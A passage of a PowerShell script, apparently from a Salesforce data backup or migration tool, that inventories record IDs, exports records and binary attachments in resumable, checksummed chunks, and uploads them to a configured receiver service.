    $url = $salesforceOrigin + "/services/data/" + $apiVersion + "/queryAll?q=" + [Uri]::EscapeDataString($soql)
    while ($url) {
      $page = Invoke-SfJson -Url $url
      $unique = [Collections.Generic.HashSet[string]]::new([StringComparer]::Ordinal)
      foreach ($record in @($page.records)) {
        if ($record -and $record.Id) { [void]$unique.Add([string]$record.Id) }
      }
      [string[]]$ids = @($unique)
      [Array]::Sort($ids, [StringComparer]::Ordinal)
      $body = Join-Path $workRoot ($Name + "-" + $Shard + "-" + $PID + "-unordered.tmp")
      [IO.File]::WriteAllText($body, (($ids -join "`n") + $(if ($ids.Count) { "`n" } else { "" })), $script:utf8NoBom)
      try {
        Send-InventoryIds -Name $Name -Scope $Shard -Path $body -Cursor $(if ($ids.Count) { $ids[-1] } else { "" }) -Done ([bool]$page.done) -Unordered | Out-Null
      }
      finally { Remove-Item -LiteralPath $body -Force -ErrorAction SilentlyContinue }
      if ($page.done) { return }
      $next = [string]$page.nextRecordsUrl
      if (-not $next.StartsWith("/services/data/" + $apiVersion + "/", [StringComparison]::Ordinal)) {
        throw "Salesforce returned an unfinished scan page without a valid locator"
      }
      $url = $salesforceOrigin + $next
    }
  }

  function Export-BulkInventory {
    param([string]$Name, [int]$Shard, [object]$Scope)
    if ($Scope.cursor -or $Scope.start -or $Scope.end) { return $false }
    $soql = "SELECT Id FROM " + $Name
    if ($Scope.where) { $soql += " WHERE " + [string]$Scope.where }
    $rootUrl = $salesforceOrigin + "/services/data/" + $apiVersion
    $body = @{ operation = "queryAll"; query = $soql; contentType = "CSV"; columnDelimiter = "COMMA"; lineEnding = "LF" } | ConvertTo-Json -Compress
    $job = (Invoke-SfRaw -Method POST -Url ($rootUrl + "/jobs/query") -Body $body) | ConvertFrom-Json
    $jobId = [string]$job.id
    if ($jobId -notmatch '^[A-Za-z0-9]{15}([A-Za-z0-9]{3})?$') { throw "Bulk job returned an invalid ID" }
    $locator = ""
    $status = $null
    for ($poll = 0; $poll -lt 720; $poll++) {
      $status = (Invoke-SfRaw -Method GET -Url ($rootUrl + "/jobs/query/" + $jobId)) | ConvertFrom-Json
      if ($status.state -eq "JobComplete") { break }
      if ($status.state -eq "Failed" -or $status.state -eq "Aborted") { throw ("Bulk " + $status.state + ": " + $status.errorMessage) }
      Start-Sleep -Seconds 5
    }
    if ($status.state -ne "JobComplete") { throw "Bulk inventory timed out" }
    if ($null -eq $status.numberRecordsProcessed) { throw "Bulk job did not report a record count" }
    $expected = [long]$status.numberRecordsProcessed
    if ($expected -lt 0) { throw "Bulk job returned an invalid record count" }
    $total = [long]0
    $seenLocators = [Collections.Generic.HashSet[string]]::new([StringComparer]::Ordinal)
    do {
      $resultUrl = $rootUrl + "/jobs/query/" + $jobId + "/results?maxRecords=10000"
      if ($locator) { $resultUrl += "&locator=" + [Uri]::EscapeDataString($locator) }
      $csv = Join-Path $workRoot ($Name + "-" + $Shard + "-" + $PID + "-bulk.csv")
      $idsPath = Join-Path $workRoot ($Name + "-" + $Shard + "-" + $PID + "-bulk-ids.tmp")
      try {
        $result = Invoke-SfRaw -Method GET -Url $resultUrl -Output $csv
        $nextLocator = [string]$result.Locator
        if (-not $nextLocator) { throw "Bulk result page has no Sforce-Locator" }
        if ($nextLocator -ne "null" -and -not $seenLocators.Add($nextLocator)) { throw "Bulk result locator repeated" }
        $reader = New-Object IO.StreamReader($csv, [Text.Encoding]::UTF8)
        $writer = New-Object IO.StreamWriter($idsPath, $false, $script:utf8NoBom)
        $pageRows = 0
        $lastId = ""
        try {
          $header = [string]$reader.ReadLine()
          if ($header.Trim([char]0xFEFF).Trim('"') -ne "Id") { throw "Bulk result page has an invalid CSV header" }
          while (($line = $reader.ReadLine()) -ne $null) {
            $id = $line.Trim().Trim('"')
            if ($id -notmatch '^[A-Za-z0-9]{15}([A-Za-z0-9]{3})?$') { throw "Invalid Bulk inventory Id" }
            $writer.WriteLine($id)
            $lastId = $id
            $pageRows++
            if ($pageRows -gt 10000) { throw "Bulk result exceeded requested page size" }
          }
        }
        finally { $writer.Dispose(); $reader.Dispose() }
        if ($result.NumberOfRecords -and ([string]$result.NumberOfRecords -notmatch '^[0-9]+$' -or [long]$result.NumberOfRecords -ne $pageRows)) {
          throw "Bulk result page count does not match Sforce-NumberOfRecords"
        }
        $total += $pageRows
        if ($total -gt $expected) { throw "Bulk result count exceeds completed job count" }
        Send-InventoryIds -Name $Name -Scope $Shard -Path $idsPath -Cursor $lastId -Done $false -Unordered | Out-Null
        $locator = $nextLocator
      }
      finally {
        Remove-Item -LiteralPath $csv -Force -ErrorAction SilentlyContinue
        Remove-Item -LiteralPath $idsPath -Force -ErrorAction SilentlyContinue
      }
    } while ($locator -ne "null")
    if ($total -ne $expected) { throw ("Bulk result count " + $total + " differs from completed job count " + $expected) }
    $empty = Join-Path $workRoot ($Name + "-" + $Shard + "-" + $PID + "-bulk-done.tmp")
    [IO.File]::WriteAllText($empty, "", $script:utf8NoBom)
    try {
      Send-InventoryIds -Name $Name -Scope $Shard -Path $empty -Cursor "" -Done $true -Unordered | Out-Null
    }
    finally { Remove-Item -LiteralPath $empty -Force -ErrorAction SilentlyContinue }
    Write-Log ("[$Name] Bulk inventory shard " + ($Shard + 1) + " complete: " + $total + " rows")
    return $true
  }

  function Export-Inventory {
    param([string]$Name, [object]$Describe, [int]$Shard = 0)
    $inventory = Get-Inventory -Name $Name
    if (-not $inventory -or $inventory.done) {
      return
    }
    $scopes = @($inventory.scopes)
    if ($Shard -ge $scopes.Count) {
      return
    }
    $scope = $scopes[$Shard]
    if ($scope.done) {
      return
    }
    if ($useBulkInventory -and (Test-ReceiverUnorderedSafe)) {
      try {
        if (Export-BulkInventory -Name $Name -Shard $Shard -Scope $scope) { return }
      }
      catch {
        if ($script:apiStop -or [string]$_.Exception.Message -match '^Receiver (HTTP|upload failed)') { throw }
        Write-Log -Level "warn" -Message ("[$Name] Bulk inventory failed; using REST cursor scan: " + $_.Exception.Message)
      }
    }
    elseif ($useBulkInventory) {
      Write-Log -Level "warn" -Message ("[$Name] receiver lacks safe unordered replay; using sorted REST scan")
    }
    $pageSize = 2000
    $lastMilestone = [long]([long]$inventory.id_count / 10000)
    while (-not $inventory.done -and -not $scope.done) {
      $cursor = [string]$scope.cursor
      $clauses = New-Object 'System.Collections.Generic.List[string]'
      if ($scope.where) {
        $clauses.Add([string]$scope.where)
      }
      $lower = $cursor
      if (-not $lower) {
        $lower = [string]$scope.start
      }
      if ($lower) {
        $clauses.Add("Id > '" + $lower + "'")
      }
      if ($scope.end) {
        $clauses.Add("Id <= '" + [string]$scope.end + "'")
      }
      $limit = $pageSize
      try {
        $page = Get-SfPage -Name $Name -Select "Id" -Where ($clauses -join " AND ") -Limit $limit
      }
      catch {
        $message = [string]$_.Exception.Message
        if ($message -match "OPERATION_TOO_LARGE|QUERY_TIMEOUT") {
          if (Split-Shard -Name $Name -Shard $Shard -Describe $Describe) {
            $inventory = Get-Inventory -Name $Name
            $scopes = @($inventory.scopes)
            $scope = $scopes[$Shard]
            continue
          }
          if ($message -match "OPERATION_TOO_LARGE" -and $pageSize -gt 100) {
            $pageSize = [Math]::Max(100, [int][Math]::Floor($pageSize / 2))
            Write-Log -Level "warn" -Message ("[$Name] scan page of " + $limit + " failed; retrying with " + $pageSize)
            continue
          }
          Export-UnorderedScope -Name $Name -Shard $Shard -Scope $scope
          return
        }
        throw
      }
      $ids = @($page.records | ForEach-Object { [string]$_.Id } | Where-Object { $_ })
      $last = $cursor
      if ($ids.Count -gt 0) { $last = [string]$ids[-1] }
      if ($ids.Count -eq 0 -and -not $page.done) { throw "Salesforce returned an empty unfinished scan page" }
      if ($ids.Count -gt 0 -and $cursor -and [string]::CompareOrdinal($ids[0], $cursor) -le 0) { throw "Salesforce scan did not advance" }
      for ($i = 1; $i -lt $ids.Count; $i++) {
        if ([string]::CompareOrdinal($ids[$i - 1], $ids[$i]) -ge 0) { throw "Salesforce scan IDs are not strictly ordered" }
      }
      $scopeDone = [bool]$page.done -and $ids.Count -eq 0
      $body = Join-Path $workRoot ($Name + "-" + $Shard + "-" + $PID + "-ids.tmp")
      [IO.File]::WriteAllText($body, (($ids -join "`n") + $(if ($ids.Count -gt 0) { "`n" } else { "" })), (New-Object Text.UTF8Encoding($false)))
      try {
        $inventory = Send-InventoryIds -Name $Name -Scope $Shard -Path $body -Cursor $(if ($ids.Count -gt 0) { $last } else { "" }) -Done $scopeDone
      }
      finally {
        Remove-Item -LiteralPath $body -Force -ErrorAction SilentlyContinue
      }
      $scopes = @($inventory.scopes)
      $scope = $scopes[$Shard]
      $milestone = [long]([long]$inventory.id_count / 10000)
      if ($milestone -gt $lastMilestone) {
        $lastMilestone = $milestone
        Write-Log ("[$Name] inventory: " + $inventory.id_count + " records, shard " + ($Shard + 1) + "/" + $scopes.Count)
      }
    }
    if ($scope.done) {
      Write-Log ("[$Name] shard " + ($Shard + 1) + "/" + $scopes.Count + " complete: " + $inventory.id_count + " records total")
    }
  }

  function Get-Sample {
    param([string]$Name, [int]$Size)
    return Invoke-Receiver -Method GET -Path ("/sample/" + [Uri]::EscapeDataString($Name) + "/" + $Size) -Allow404
  }

  function Export-Sample {
    param([string]$Name, [int]$Size, [object]$Describe)
    $existing = Get-Sample -Name $Name -Size $Size
    if ($existing) {
      Write-Log ("[$Name] sample already stored: " + $existing.count + " records, " + (Format-Size -Bytes ([long]$existing.bytes)))
      return
    }
    $fields = @(Get-SafeFields -Name $Name -Fields (Get-FieldNames -Describe $Describe))
    $objectWork = Join-Path $workRoot $Name
    [IO.Directory]::CreateDirectory($objectWork) | Out-Null
    $csvPath = Join-Path $objectWork ("sample-" + $Size + ".csv")
    $ids = New-Object 'System.Collections.Generic.List[string]'
    $after = ""
    while ($ids.Count -lt $Size) {
      $limit = [Math]::Min(1000, $Size - $ids.Count)
      $window = Get-InventoryIds -Name $Name -After $after -Limit $limit
      $page = @($window.ids | Where-Object { $_ })
      if ($page.Count -eq 0) {
        break
      }
      foreach ($id in $page) {
        $ids.Add($id)
      }
      $after = [string]$page[$page.Count - 1]
      if ([bool]$window.done) {
        break
      }
    }
    $writer = New-Object IO.StreamWriter($csvPath, $false, (New-Object Text.UTF8Encoding($false)))
    $rows = 0
    try {
      Write-CsvRow -Writer $writer -Values $fields
      for ($offset = 0; $offset -lt $ids.Count; $offset += 100) {
        $last = [Math]::Min($offset + 99, $ids.Count - 1)
        $batch = @($ids[$offset..$last])
        Send-RecordBatch -Writer $writer -Name $Name -Fields $fields -Ids $batch
        $rows += $batch.Count
        Write-Log ("[$Name] sample: " + $rows + "/" + $ids.Count + " records")
      }
      $writer.Flush()
      $writer.BaseStream.Flush($true)
    }
    finally {
      $writer.Dispose()
    }
    $hash = Get-Sha256 -Path $csvPath
    $bytes = (Get-Item -LiteralPath $csvPath).Length
    try {
      Invoke-Receiver -Method POST -Path ("/sample/" + [Uri]::EscapeDataString($Name) + "/" + $Size) -File $csvPath -Headers @{
        "X-Record-Count" = [string]$rows
        "X-Sha256" = $hash
      } | Out-Null
    }
    finally {
      Remove-Item -LiteralPath $csvPath -Force -ErrorAction SilentlyContinue
    }
    $script:runBytes += $bytes
    Write-Log ("[$Name] sample stored: " + $rows + " of " + $Size + " records, " + (Format-Size -Bytes $bytes))
  }

  function Convert-CsvValue {
    param([object]$Value)
    if ($null -eq $Value) {
      return ""
    }
    if ($Value -is [string]) {
      return $Value
    }
    if ($Value -is [DateTime]) {
      return $Value.ToUniversalTime().ToString("o", [Globalization.CultureInfo]::InvariantCulture)
    }
    if ($Value -is [ValueType]) {
      return [Convert]::ToString($Value, [Globalization.CultureInfo]::InvariantCulture)
    }
    return $Value | ConvertTo-Json -Depth 20 -Compress
  }

  function Write-CsvRow {
    param([IO.StreamWriter]$Writer, [object[]]$Values)
    $parts = New-Object string[] $Values.Count
    for ($i = 0; $i -lt $Values.Count; $i++) {
      $parts[$i] = '"' + (Convert-CsvValue -Value $Values[$i]).Replace('"', '""') + '"'
    }
    $Writer.WriteLine($parts -join ",")
  }

  function Get-SfPage {
    param([string]$Name, [string]$Select, [string]$Where, [int]$Limit)
    $soql = "SELECT " + $Select + " FROM " + $Name
    if ($Where) { $soql += " WHERE " + $Where }
    $soql += " ORDER BY Id LIMIT " + $Limit
    return Invoke-SfJson -Url ($salesforceOrigin + "/services/data/" + $apiVersion + "/queryAll?q=" + [Uri]::EscapeDataString($soql))
  }

  function Get-SfRecords {
    param([string]$Name, [string[]]$Fields, [string[]]$Ids)
    $quoted = @($Ids | ForEach-Object { "'" + $_ + "'" })
    $soql = "SELECT " + ($Fields -join ",") + " FROM " + $Name + " WHERE Id IN (" + ($quoted -join ",") + ")"
    $url = $salesforceOrigin + "/services/data/" + $apiVersion + "/queryAll?q=" + [Uri]::EscapeDataString($soql)
    $rows = New-Object 'System.Collections.Generic.List[object]'
    while ($url) {
      $page = Invoke-SfJson -Url $url
      foreach ($row in @($page.records)) { if ($row) { $rows.Add($row) } }
      if ($page.done) { $url = $null }
      elseif ($page.nextRecordsUrl) { $url = $salesforceOrigin + $page.nextRecordsUrl }
      else { throw "Salesforce returned an unfinished record page without a locator" }
    }
    return $rows.ToArray()
  }

  function Get-SfRecordFragment {
    param([string]$Name, [string[]]$Fields, [string]$Id)
    try {
      $rows = @(Get-SfRecords -Name $Name -Fields $Fields -Ids @($Id))
      if ($rows.Count -ne 1 -or [string]$rows[0].Id -ne $Id) {
        throw "Scanned record $Id is missing from Salesforce; download remains incomplete"
      }
      $value = @{}
      foreach ($field in $Fields) { $value[$field] = $rows[0].$field }
      return $value
    }
    catch {
      $reason = [string]$_.Exception.Message
      if ($reason -notmatch "OPERATION_TOO_LARGE|QUERY_TIMEOUT|HTTP 414" -or $Fields.Count -le 2) { throw }
      $rest = @($Fields | Where-Object { $_ -ne "Id" })
      $half = [int][Math]::Floor($rest.Count / 2)
      $left = Get-SfRecordFragment -Name $Name -Fields (@("Id") + @($rest[0..($half - 1)])) -Id $Id
      $right = Get-SfRecordFragment -Name $Name -Fields (@("Id") + @($rest[$half..($rest.Count - 1)])) -Id $Id
      foreach ($field in $right.Keys) { $left[$field] = $right[$field] }
      return $left
    }
  }

  function Send-RecordBatch {
    param([IO.StreamWriter]$Writer, [string]$Name, [string[]]$Fields, [string[]]$Ids)
    if ($Ids.Count -gt 500) {
      $half = [int][Math]::Floor($Ids.Count / 2)
      Send-RecordBatch -Writer $Writer -Name $Name -Fields $Fields -Ids @($Ids[0..($half - 1)])
      Send-RecordBatch -Writer $Writer -Name $Name -Fields $Fields -Ids @($Ids[$half..($Ids.Count - 1)])
      return
    }
    $merged = @{}
    try {
      $rows = @(Get-SfRecords -Name $Name -Fields $Fields -Ids $Ids)
      foreach ($row in $rows) {
        $id = [string]$row.Id
        if ($Ids -notcontains $id -or $merged.ContainsKey($id)) { throw "Unexpected or duplicate record ID from Salesforce" }
        $merged[$id] = $row
      }
    }
    catch {
      $reason = [string]$_.Exception.Message
      if ($reason -match "OPERATION_TOO_LARGE|QUERY_TIMEOUT|HTTP 414" -and $Ids.Count -gt 1) {
        $half = [int][Math]::Floor($Ids.Count / 2)
        Send-RecordBatch -Writer $Writer -Name $Name -Fields $Fields -Ids @($Ids[0..($half - 1)])
        Send-RecordBatch -Writer $Writer -Name $Name -Fields $Fields -Ids @($Ids[$half..($Ids.Count - 1)])
        return
      }
      if ($reason -match "OPERATION_TOO_LARGE|QUERY_TIMEOUT|HTTP 414" -and $Ids.Count -eq 1 -and $Fields.Count -gt 2) {
        $merged[$Ids[0]] = Get-SfRecordFragment -Name $Name -Fields $Fields -Id $Ids[0]
      }
      else { throw }
    }
    foreach ($id in $Ids) {
      if (-not $merged.ContainsKey($id)) { throw "Scanned record $id is missing from Salesforce; download remains incomplete" }
    }
    foreach ($id in $Ids) {
      $row = $merged[$id]
      $values = @($Fields | ForEach-Object { $row.$_ })
      Write-CsvRow -Writer $Writer -Values $values
    }
    $Writer.Flush()
    $Writer.BaseStream.Flush($true)
  }

  function Send-Chunk {
    param([string]$Name, [int]$Number, [int]$Size, [string]$Path, [string]$Cursor, [long]$Count, [bool]$Done)
    if ($Cursor -and $Cursor -notmatch '^[A-Za-z0-9]{1,64}$') {
      throw "Invalid local record cursor"
    }
    $hash = Get-Sha256 -Path $Path
    $bytes = (Get-Item -LiteralPath $Path).Length
    Invoke-Receiver -Method POST -Path ("/chunk/" + [Uri]::EscapeDataString($Name) + "/" + $Number) -File $Path -Headers @{
      "X-Record-Cursor" = $Cursor
      "X-Record-Count" = [string]$Count
      "X-Chunk-Size" = [string]$Size
      "X-Records-Done" = ([string]$Done).ToLowerInvariant()
      "X-Sha256" = $hash
    } | Out-Null
    $script:runBytes += $bytes
    Write-Log ("[$Name] chunk $Number uploaded: $Count records, " + (Format-Size -Bytes $bytes) + "; run total " + (Format-Size -Bytes $script:runBytes))
  }

  function Get-BinaryFields {
    param([string]$Name, [object]$Describe)
    if ($Describe) {
      $names = New-Object 'System.Collections.Generic.List[string]'
      if ($binaryFields.ContainsKey($Name)) {
        $names.Add([string]$binaryFields[$Name])
      }
      foreach ($field in @($Describe.fields | Where-Object {
            $_.name -and $_.type -eq "base64" -and -not $_.deprecatedAndHidden -and
            ($null -eq $_.queryable -or [bool]$_.queryable)
          })) {
        if (-not $names.Contains([string]$field.name)) {
          $names.Add([string]$field.name)
        }
      }
      return @($names)
    }
    if ($binaryFields.ContainsKey($Name)) {
      return @([string]$binaryFields[$Name])
    }
    return @()
  }

  function Get-BinarySpec {
    param([string]$Name, [object]$Row, [string]$Field)
    if ($Name -eq "ContentNote") {
      return @($Field, ([string]$Row.Title + ".txt"))
    }
    $file = [string]$Row.PathOnClient
    if (-not $file) { $file = [string]$Row.FileName }
    if (-not $file) { $file = [string]$Row.Name }
    if (-not $file) { $file = [string]$Row.Title }
    if (-not $file) { $file = [string]$Row.Subject }
    if (-not $file) { $file = [string]$Row.DeveloperName }
    $ext = [string]$Row.FileExtension
    if ($file -and $ext -and -not $file.ToLowerInvariant().EndsWith("." + $ext.ToLowerInvariant())) {
      $file = $file + "." + $ext
    }
    return @($Field, $file)
  }

  function Test-SfHost {
    param([string]$HostName)
    $h = $HostName.ToLowerInvariant()
    return $h.EndsWith(".my.salesforce.com") -or $h.EndsWith(".file.force.com")
  }

  function Save-Binary {
    param([string]$Name, [string]$Id, [string]$Field, [string]$Path)
    $url = $salesforceOrigin + "/services/data/" + $apiVersion + "/sobjects/" + [Uri]::EscapeDataString($Name) + "/" + [Uri]::EscapeDataString($Id) + "/" + [Uri]::EscapeDataString($Field)
    for ($redirect = 0; $redirect -le 3; $redirect++) {
      Register-ApiCall
      $request = New-SfRequest -Url $url -Timeout 600000
      $request.Accept = "application/octet-stream"
      $response = $null
      try {
        $response = [Net.HttpWebResponse]$request.GetResponse()
        $status = [int]$response.StatusCode
        if ($status -ge 300 -and $status -lt 400 -and $response.Headers["Location"]) {
          $next = (New-Object Uri([Uri]$url, [string]$response.Headers["Location"])).AbsoluteUri
          $uri = [Uri]$next
          if ($uri.Scheme -ne "https" -or -not (Test-SfHost -HostName $uri.Host)) {
            throw "Unapproved Salesforce redirect"
          }
          $response.Dispose()
          $response = $null
          $url = $next
          continue
        }
        if ($status -lt 200 -or $status -ge 300) {
          throw "Binary HTTP $status"
        }
        $input = $response.GetResponseStream()
        $output = [IO.File]::Create($Path)
        $sha = [Security.Cryptography.SHA256]::Create()
        $buffer = New-Object byte[] (1MB)
        $total = [long]0
        try {
          while (($read = $input.Read($buffer, 0, $buffer.Length)) -gt 0) {
            $output.Write($buffer, 0, $read)
            $sha.TransformBlock($buffer, 0, $read, $null, 0) | Out-Null
            $total += $read
          }
          $sha.TransformFinalBlock((New-Object byte[] 0), 0, 0) | Out-Null
          $output.Flush()
          $output.Flush($true)
          return [pscustomobject]@{ Bytes = $total; Hash = ([BitConverter]::ToString($sha.Hash)).Replace("-", "").ToLowerInvariant() }
        }
        finally {
          $output.Dispose()
          $input.Dispose()
          $sha.Dispose()
        }
      }
      finally {
        if ($response) {
          $response.Dispose()
        }
      }
    }
    throw "Too many binary redirects"
  }

  function Get-BinaryWithRetry {
    param([string]$Name, [string]$Id, [string]$Field, [string]$Path)
    for ($attempt = 1; $attempt -le 4; $attempt++) {
      try { return Save-Binary -Name $Name -Id $Id -Field $Field -Path $Path }
      catch {
        $errorValue = $_.Exception
        while ($errorValue.InnerException) { $errorValue = $errorValue.InnerException }
        $response = $null
        if ($errorValue -is [Net.WebException]) { $response = $errorValue.Response }
        $status = 0
        if ($response) { $status = [int]$response.StatusCode }
        if ($status -eq 403) {
          try {
            $reader = [IO.StreamReader]::new($response.GetResponseStream())
            try { Register-ApiLimit -Text $reader.ReadToEnd() | Out-Null }
            finally { $reader.Dispose() }
          }
          catch { }
        }
        $transient = ($status -eq 429 -or $status -ge 500 -or ($errorValue -is [Net.WebException] -and -not $response))
        if (-not $transient -or $attempt -eq 4) {
          if ($response) { $response.Dispose() }
          throw
        }
        Remove-Item -LiteralPath $Path -Force -ErrorAction SilentlyContinue
        $delay = [Math]::Min(30, [Math]::Pow(2, $attempt)) + ((Get-Random -Minimum 0 -Maximum 1000) / 1000.0)
        if ($response -and [string]$response.Headers["Retry-After"] -match '^[0-9]+$') {
          $delay = [Math]::Max($delay, [double]$response.Headers["Retry-After"])
        }
        if ($response) { $response.Dispose() }
        Write-Log -Level "warn" -Message ("[$Name] binary $Id $Field retry $attempt after HTTP $status")
        Start-Sleep -Seconds $delay
      }
    }
  }

  function Export-InventoryBinaries {
    param([string]$Name, [object]$State, [object]$Describe)
    if ($State.binary_done) {
      return
    }
    $fields = @(Get-BinaryFields -Name $Name -Describe $Describe)
    if ($fields.Count -eq 0) {
      return
    }
    Write-Log ("[$Name] binary fields: " + ($fields -join ", "))
    $objectWork = Join-Path $workRoot $Name
    [IO.Directory]::CreateDirectory($objectWork) | Out-Null
    $candidates = @("PathOnClient", "FileName", "Name", "Title", "Subject", "DeveloperName", "FileExtension")
    $present = @()
    if ($Describe) {
      $described = @($Describe.fields | Where-Object { $_.name } | ForEach-Object { [string]$_.name })
      $present = @($candidates | Where-Object { $described -contains $_ })
    }
    if ($present.Count -eq 0) {
      $present = @("Name")
    }
    $select = (@("Id") + $present) -join ", "
    while (-not $State.binary_done) {
      $window = Get-InventoryIds -Name $Name -After ([string]$State.binary_cursor) -Limit 100
      $ids = @($window.ids | Where-Object { $_ })
      if ($ids.Count -eq 0) {
        if (-not $window.done) { throw "Binary inventory page is empty before completion" }
        Invoke-Receiver -Method POST -Path ("/files-done/" + [Uri]::EscapeDataString($Name)) | Out-Null
        return
      }
      $rows = @(Get-SfRecords -Name $Name -Fields (@("Id") + $present) -Ids $ids)
      $returned = @($rows | ForEach-Object { [string]$_.Id } | Sort-Object -Unique)
      if ($returned.Count -ne $ids.Count -or @($ids | Where-Object { $returned -notcontains $_ }).Count -gt 0) {
        throw "Binary metadata is missing for scanned IDs; download remains incomplete"
      }
      $uploaded = @{}
      foreach ($row in $rows) {
        $id = [string]$row.Id
        foreach ($field in $fields) {
          $spec = Get-BinarySpec -Name $Name -Row $row -Field $field
          $fileName = $spec[1]
          if (-not $fileName) {
            $fileName = $id + "_" + $field + ".bin"
          }
          elseif ($fields.Count -gt 1) {
            $fileName = $field + "_" + $fileName
          }
          $part = Join-Path $objectWork ($id + ".part")
          try {
            $result = Get-BinaryWithRetry -Name $Name -Id $id -Field $field -Path $part
          }
          catch {
            Remove-Item -LiteralPath $part -Force -ErrorAction SilentlyContinue
            throw
          }
          Invoke-Receiver -Method POST -Path ("/file/" + [Uri]::EscapeDataString($Name) + "/" + [Uri]::EscapeDataString($id)) -File $part -Headers @{
            "X-Binary-Field" = $field
            "X-File-Name" = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($fileName))
            "X-File-Bytes" = [string]$result.Bytes
            "X-Sha256" = $result.Hash
            "X-Defer-Cursor" = "true"
          } | Out-Null
          $script:runBytes += $result.Bytes
          Remove-Item -LiteralPath $part -Force
          $uploaded[$id] = $true
          Write-Log ("[$Name] binary $id $field uploaded: " + (Format-Size -Bytes $result.Bytes) + "; run total " + (Format-Size -Bytes $script:runBytes))
        }
      }
      $lastId = [string]$ids[-1]
      Invoke-Receiver -Method POST -Path ("/binary-cursor/" + [Uri]::EscapeDataString($Name) + "/" + [Uri]::EscapeDataString($lastId)) | Out-Null
      $State = Get-State -Name $Name
    }
  }

  function Export-InventoryRecords {
    param([string]$Name, [int]$Size, [object]$Describe, [object]$State)
    $fields = @(Get-FieldNames -Describe $Describe)
    $fieldHash = Get-TextSha256 -Text ($fields -join ",")
    $objectWork = Join-Path $workRoot $Name
    [IO.Directory]::CreateDirectory($objectWork) | Out-Null
    while (-not $State.records_done) {
      $number = [int]$State.next_chunk
      $chunkBase = Join-Path $objectWork ("inv-" + $number.ToString("D4"))
      $statePath = $chunkBase + ".json"
      $idsPath = $chunkBase + ".ids"
      $csvPath = $chunkBase + ".csv"
      $currentName = "inv-" + $number.ToString("D4")
      Get-ChildItem -LiteralPath $objectWork -Filter "inv-*" -File -ErrorAction SilentlyContinue |
        Where-Object { $_.Name -notlike ($currentName + ".*") } |
        Remove-Item -Force -ErrorAction SilentlyContinue
      $local = $null
      if (Test-Path -LiteralPath $statePath) {
        try {
          $candidate = Read-Json -Path $statePath
        }
        catch {
          $candidate = $null
        }
        if ($candidate -and
          [int]$candidate.chunk -eq $number -and
          [string]$candidate.start_cursor -eq [string]$State.record_cursor -and
          [int]$candidate.format_version -eq $localFormat -and
          [int]$candidate.chunk_size -eq $Size -and
          [string]$candidate.field_hash -eq $fieldHash) {
          $local = $candidate
        }
      }
      if ($local -and @("ids", "records", "upload") -notcontains [string]$local.phase) {
        $local = $null
      }
      if ($local -and -not (Test-Path -LiteralPath $idsPath)) {
        $local = $null
      }
      if ($local -and (Get-Item -LiteralPath $idsPath).Length -lt [long]$local.id_bytes) {
        $local = $null
      }
      if ($local -and ([long]$local.csv_bytes -gt 0 -or $local.phase -eq "upload")) {
        if (-not (Test-Path -LiteralPath $csvPath)) {
          $local = $null
        }
        elseif ((Get-Item -LiteralPath $csvPath).Length -lt [long]$local.csv_bytes) {
          $local = $null
        }
      }
      if (-not $local) {
        Get-ChildItem -LiteralPath $objectWork -Filter ($currentName + "*") -ErrorAction SilentlyContinue | Remove-Item -Force
        $local = [pscustomobject]@{
          chunk = $number
          start_cursor = [string]$State.record_cursor
          format_version = $localFormat
          chunk_size = $Size
          field_hash = $fieldHash
          exhausted = $false
          phase = "ids"
          record_line = 0
          rows_written = 0
          id_count = 0
          id_bytes = 0
          csv_bytes = 0
          last_id = ""
        }
        Save-Json -Path $statePath -Value $local
      }
      if ($local.phase -eq "ids") {
        $after = [string]$local.start_cursor
        $window = Get-InventoryIds -Name $Name -After $after -Limit $Size
        $ids = @($window.ids | Where-Object { $_ })
        if ($ids.Count -eq 0) {
          if ($window.done) {
            Invoke-Receiver -Method POST -Path ("/records-done/" + [Uri]::EscapeDataString($Name)) | Out-Null
            Get-ChildItem -LiteralPath $objectWork -Filter ($currentName + "*") -ErrorAction SilentlyContinue | Remove-Item -Force
            return (Get-State -Name $Name)
          }
          throw "Inventory has no IDs but is not complete"
        }
        [IO.File]::WriteAllText($idsPath, (($ids -join "`n") + "`n"), (New-Object Text.UTF8Encoding($false)))
        $local.id_count = $ids.Count
        $local.id_bytes = (Get-Item -LiteralPath $idsPath).Length
        $local.last_id = [string]$ids[-1]
        $local.exhausted = [bool]$window.done -and $ids.Count -lt $Size
        $local.phase = "records"
        Save-Json -Path $statePath -Value $local
      }
      if ($local.phase -eq "records") {
        $newCsv = -not (Test-Path -LiteralPath $csvPath)
        if (-not $newCsv) {
          $csvStream = [IO.File]::Open($csvPath, [IO.FileMode]::Open, [IO.FileAccess]::Write, [IO.FileShare]::ReadWrite)
          try {
            $csvStream.SetLength([long]$local.csv_bytes)
          }
          finally {
            $csvStream.Dispose()
          }
        }
        $writer = New-Object IO.StreamWriter($csvPath, (-not $newCsv), (New-Object Text.UTF8Encoding($false)))
        try {
          if ($newCsv -or [long]$local.csv_bytes -eq 0) {
            Write-CsvRow -Writer $writer -Values $fields
            $writer.Flush()
            $writer.BaseStream.Flush($true)
            $local.csv_bytes = $writer.BaseStream.Length
            Save-Json -Path $statePath -Value $local
          }
          $reader = [IO.File]::OpenText($idsPath)
          try {
            $lineNumber = 0
            while ($lineNumber -lt $local.record_line) {
              if ($null -eq $reader.ReadLine()) {
                throw "Local ID file is shorter than saved state"
              }
              $lineNumber++
            }
            $ids = New-Object 'System.Collections.Generic.List[string]'
            while ($true) {
              $line = $reader.ReadLine()
              if ($null -ne $line) {
                $ids.Add($line)
                $lineNumber++
              }
              if ($ids.Count -eq 100 -or ($null -eq $line -and $ids.Count -gt 0)) {
                Send-RecordBatch -Writer $writer -Name $Name -Fields $fields -Ids $ids.ToArray()
                $local.record_line += $ids.Count
                $local.rows_written += $ids.Count
                $local.last_id = $ids[$ids.Count - 1]
                $local.csv_bytes = $writer.BaseStream.Length
                Save-Json -Path $statePath -Value $local
                $ids.Clear()
                Write-Log ("[$Name] chunk ${number}: " + $local.rows_written + "/" + $local.id_count + " records")
              }
              if ($null -eq $line) {
                break
              }
            }
          }
          finally {
            $reader.Dispose()
          }
        }
        finally {
          $writer.Dispose()
        }
        $local.phase = "upload"
        Save-Json -Path $statePath -Value $local
      }
      Send-Chunk -Name $Name -Number $number -Size $Size -Path $csvPath -Cursor ([string]$local.last_id) -Count ([long]$local.rows_written) -Done ([bool]$local.exhausted)
      Remove-Item -LiteralPath $statePath -Force
      Remove-Item -LiteralPath $idsPath -Force
      Remove-Item -LiteralPath $csvPath -Force
      $State = Get-State -Name $Name
    }
